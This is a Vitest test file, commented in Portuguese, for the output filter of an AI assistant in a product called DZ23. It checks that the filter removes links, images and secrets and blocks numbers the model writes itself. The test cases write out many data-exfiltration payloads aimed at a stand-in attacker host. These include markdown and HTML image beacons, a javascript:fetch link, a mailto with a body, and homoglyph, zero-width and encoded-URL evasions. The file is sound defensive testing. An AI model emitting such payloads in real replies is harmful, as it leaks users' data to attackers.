import { describe, expect, it } from 'vitest';

import { checkModelNumbers, filterOutput, wrapUntrusted } from '../api/src/ai/safety/index.js';

// F7-A4: a resposta do modelo também é conferida. Tudo SINTETICO.

const jwt = ['eyJhbGciOiJIUzI1NiJ9', 'eyJzdWIiOiJTSU5URVRJQ08ifQ', 'abcdefghijklmnop'].join('.');

describe('filterOutput: link, imagem e endereço não levam dado para fora', () => {
  it.each([
    ['imagem remota', '![x](https://ataque.exemplo/?d=123)'],
    ['imagem com texto', 'Veja ![saldo](https://ataque.exemplo/p.png?s=620) agora'],
    ['imagem por referência', '![x][1]\n\n[1]: https://ataque.exemplo/?d=123'],
    ['imagem com endereço em outra linha', '![x](\nhttps://ataque.exemplo/?d=123\n)'],
    ['HTML img', '<img src="https://ataque.exemplo/?d=123">'],
    ['HTML img sem aspas e sem fechar', '<img src=//ataque.exemplo/?d=123 '],
    ['HTML link', '<a href="https://ataque.exemplo/?d=123">abrir</a>'],
    ['link com rótulo', '[abra aqui](https://ataque.exemplo/?d=123)'],
    ['link com rótulo do DZ23', '[https://app.dz23.com.br](https://ataque.exemplo/?d=123)'],
    ['link entre sinais', '<https://ataque.exemplo/?d=123>'],
    ['link solto', 'acesse https://ataque.exemplo/?d=123.'],
    ['sem esquema', 'acesse ataque.exemplo/?d=123'],
    ['com www', 'acesse www.ataque.exemplo'],
    ['domínio comum solto', 'acesse ataque-exemplo.com agora'],
    ['protocolo relativo', 'acesse //ataque.exemplo/d/123'],
    ['maiúsculas', 'HTTPS://ATAQUE.EXEMPLO/?D=123'],
    ['invisível no meio', 'https://ata\u200bque.exemplo/?d=123'],
    ['largura total', 'https\uff1a\uff0f\uff0fataque.exemplo\uff0f?d=123'],
    ['usuário antes do @', 'https://app.dz23.com.br@ataque.exemplo/?d=123'],
    ['domínio parecido no fim', 'https://app.dz23.com.br.ataque.exemplo/?d=123'],
    ['domínio colado', 'https://fakedz23.com.br/ataque.exemplo'],
    ['barra invertida', 'https://app.dz23.com.br\\@ataque.exemplo/?d=123'],
    ['endereço dentro do link do DZ23', 'https://app.dz23.com.br/ir?para=https://ataque.exemplo/?d=123'],
    ['endereço codificado dentro do link', 'https://app.dz23.com.br/ir?para=https%3A%2F%2Fataque.exemplo%2F'],
    ['IP', 'http://203.0.113.7/ataque.exemplo'],
    ['javascript', '[x](javascript:fetch("//ataque.exemplo"))'],
    ['data', '[x](data:text/html,ataque.exemplo)'],
    ['mailto com corpo', 'mailto:a@ataque.exemplo?body=saldo'],
    ['ftp', 'ftp://ataque.exemplo/d123'],
    ['domínio com letra cirílica', 'https://\u0430pp.dz23.com.br/ataque'],
    ['sem esquema, dentro de colchetes', '[ataque.exemplo/?d=123]'],
    ['vaga de link forjada', '\ue0000\ue001 https://ataque.exemplo'],
    ['marca que se monta ao tirar outra', '<<b>img src="https://ataque.exemplo/?d=1">'],
    ['link com rótulo partido em linhas', '[a\nb](https://ataque.exemplo/?d=123)'],
    ['porta', 'https://app.dz23.com.br:8443/ataque'],
    ['endereço codificado três vezes', 'https://app.dz23.com.br/ir?p=https%25253A%25252F%25252Fataque.exemplo'],
    ['definição de referência com espaço', '[x][1]\n  [1]:   https://ataque.exemplo/?d=123 "t"'],
  ])('%s', (_name, text) => {
    const result = filterOutput(text);
    expect(result.text).not.toMatch(/ataque|javascript:|data:|mailto:|<img|!\[|\p{Co}/iu);
    expect(result.removed.length).toBeGreaterThan(0);
  });

  it.each([
    'Abra https://app.dz23.com.br/financeiro/titulos para ver.',
    'Abra [Contas a receber](https://app.dz23.com.br/financeiro/receber?situacao=vencida).',
    'Veja https://www.dz23.com.br/precos.',
    'https://dz23.com.br',
  ])('link do próprio DZ23 fica: %s', (text) => {
    expect(filterOutput(text)).toEqual({ text, removed: [] });
  });

  it('subdomínio fora da lista e http não passam', () => {
    expect(filterOutput('https://qualquer.dz23.com.br/x').removed).toEqual(['link_externo']);
    expect(filterOutput('http://app.dz23.com.br/x').removed).toEqual(['link_externo']);
  });

  it('a empresa pode ter domínio próprio liberado pelo servidor', () => {
    const text = 'Loja: https://lojasintetica.com.br/p/1';
    expect(filterOutput(text, { allowedHosts: ['lojasintetica.com.br'] })).toEqual({ text, removed: [] });
    expect(filterOutput(text).text).toBe('Loja: [link removido]');
    expect(() => filterOutput(text, { allowedHosts: ['*.com.br'] })).toThrow();
  });
});

describe('filterOutput: segredo, identificador interno e marca', () => {
  it.each([
    ['token', 'use Bearer abcdef123456'],
    ['jwt', `token ${jwt}`],
    ['senha', 'a senha é abacaxi99'],
    ['chave privada', `-----BEGIN ${'PRIVATE'} KEY-----\nMIIabacaxi99\n-----END ${'PRIVATE'} KEY-----`],
    ['banco com senha', ['postgres://dz23', 'abacaxi99@db.example/x'].join(':')],
  ])('segredo sai: %s', (_name, text) => {
    const result = filterOutput(text);
    expect(result.text).not.toMatch(/abacaxi99|abcdef123456|eyJ/u);
    expect(result.removed).toContain('segredo');
  });

  it('identificador interno sai; chave de acesso da nota fica', () => {
    const uuid = '22222222-2222-4222-8222-222222222222';
    const key = '53270112345678000195550010000001231000001230';
    const result = filterOutput(`Registro finance:installment:${uuid}, resumo ${'ab12'.repeat(16)} e nota ${key}`);
    expect(result.text).toBe(`Registro [identificador removido], resumo [identificador removido] e nota ${key}`);
    expect(result.removed).toEqual(['identificador_interno']);
  });

  it('marca da fronteira repetida pelo modelo sai', () => {
    const nonce = 'b'.repeat(32);
    const result = filterOutput(`${wrapUntrusted({ kind: 'mensagem', origin: 'x', text: 'Olá' }, nonce)}\nPosso ajudar.`);
    expect(result.text).toBe('Olá\nPosso ajudar.');
    expect(result.removed).toEqual(['marca_da_fronteira']);
  });

  it('formatação HTML sai e o texto fica, mesmo remontada', () => {
    expect(filterOutput('<b>Olá</b>, <<i>b>tudo bem?')).toEqual({ text: 'Olá, tudo bem?', removed: ['html'] });
  });

  it('resposta que era só ataque fica vazia, para quem chama usar a resposta pronta', () => {
    expect(filterOutput('![x](https://ataque.exemplo/?d=1)').text).toBe('');
  });

  it('rodar duas vezes dá o mesmo resultado', () => {
    for (const text of ['[a](https://ataque.exemplo) <b>oi</b> a senha é x1y2z3', '!![x](y)[z](//q.exemplo/)', '<<b>img src=//q.exemplo/>']) {
      const once = filterOutput(text).text;
      expect(filterOutput(once).text).toBe(once);
    }
  });

  // Respostas NORMAIS: nada pode sumir.
  const NORMAL_REPLIES = [
    'Olá! Como posso ajudar?', 'Seu pedido foi separado.Segue o prazo: 3 dias.', 'O valor é R$ 1.234,56 à vista ou 10x de R$ 123,46.',
    'Anexei o arquivo nota.pdf e o nota.xml.', 'Horário: seg. a sex., das 9h às 18h.', 'Fale com a equipe em contato@lojasintetica.com.br.',
    'O telefone é (61) 98100-3000.', 'Use a tela Financeiro > Contas a receber.', 'A senha precisa ter 8 caracteres.', 'Esqueceu a senha? Clique em "Recuperar acesso".',
    'A S.A. e a Ltda. têm regras diferentes, ex.: CNPJ.', '- Item 1\n- Item 2\n\n**Total:** {{f1}}', 'Vendas de {{f1}} em {{f2}}, segundo o relatório.',
    'Compare: 5 < 10 e 10 > 5.', 'Sim/não, e/ou: tanto faz.', 'Pedido nº 2027-000123, protocolo 20270104123456.', 'O índice é 1.5.2 (versão 27.0).', 'Que ótimo! 👨‍👩‍👧 ❤️',
  ];
  it('respostas normais passam iguais', () => {
    const changed = NORMAL_REPLIES.filter((text) => filterOutput(text).removed.length > 0);
    console.info(`[F7-A4] respostas normais: ${NORMAL_REPLIES.length}; alteradas pelo filtro de saída: ${changed.length}`);
    expect(changed).toEqual([]);
    for (const text of NORMAL_REPLIES.filter((item) => !/\p{Cf}|\ufe0f/u.test(item))) expect(filterOutput(text).text).toBe(text);
  });
});

describe('checkModelNumbers (decisão 7, R-F7-10 e R-F7-17)', () => {
  const known = ['f1', 'f2'];

  it.each([
    'Você vendeu {{f1}} em {{f2}}.',
    'Você tem um título vencido e uma parcela aberta.',
    'Um momento, vou conferir.',
    'Encontrei uma venda; quer que eu abra uma tarefa?',
    'Há dois caminhos: aprovar ou recusar.',
    'Peço mil desculpas.',
    'O DZ23 mostra isso no relatório.',
    'De uma vez por todas, um dia desses.',
    'O segundo semestre foi melhor.',
  ])('passa: %s', (text) => {
    expect(checkModelNumbers(text, { knownMarkers: known })).toEqual({ ok: true, violations: [] });
  });

  it.each([
    ['R$ 650,00', 'algarismo'],
    ['Você vendeu {{f1}} em 2026.', 'algarismo'],
    ['\uff16\uff15\uff10 reais', 'algarismo'],
    ['\u0666\u0665\u0660 reais', 'algarismo'],
    ['②④ vendas', 'algarismo'],
    ['½ do estoque', 'algarismo'],
    ['Ⅳ trimestre', 'algarismo'],
    ['6\u200b50', 'algarismo'],
    ['seiscentos e cinquenta reais', 'numero_por_extenso'],
    ['SEISCENTOS E CINQÜENTA REAIS', 'numero_por_extenso'],
    ['seiscentos-e-cinquenta reais', 'numero_por_extenso'],
    ['seis\u200bcentos reais', 'numero_por_extenso'],
    ['s\u0435iscentos reais', 'numero_por_extenso'],
    ['um milhão de reais', 'numero_por_extenso'],
    ['um real', 'numero_por_extenso'],
    ['um por cento', 'numero_por_extenso'],
    ['dez por cento de desconto', 'numero_por_extenso'],
    ['vinte e uma vendas', 'numero_por_extenso'],
    ['três novas vendas', 'numero_por_extenso'],
    ['duas parcelas', 'numero_por_extenso'],
    ['trinta dias', 'numero_por_extenso'],
    ['vinte e um de dezembro', 'numero_por_extenso'],
    ['dia vinte e um', 'numero_por_extenso'],
    ['meia dúzia de pedidos', 'numero_por_extenso'],
    ['metade das vendas', 'numero_por_extenso'],
    ['R$ seiscentos', 'numero_por_extenso'],
    ['valor de seiscentos e cinquenta', 'numero_por_extenso'],
    ['Você vendeu {{f9}}.', 'marcador_desconhecido'],
    ['Você vendeu {{ f1 }}.', 'marcador_desconhecido'],
    ['Você vendeu {{F1}}.', 'marcador_desconhecido'],
    ['Você vendeu {{f1}', 'marcador_desconhecido'],
    ['', 'vazio'],
    ['\u200b', 'vazio'],
  ])('barra: %s', (text, violation) => {
    const result = checkModelNumbers(text, { knownMarkers: known });
    expect(result.ok).toBe(false);
    expect(result.violations).toContain(violation);
  });

  it('sem lista de marcadores, todo marcador é desconhecido', () => {
    expect(checkModelNumbers('{{f1}}', { knownMarkers: [] }).violations).toEqual(['marcador_desconhecido']);
  });
});
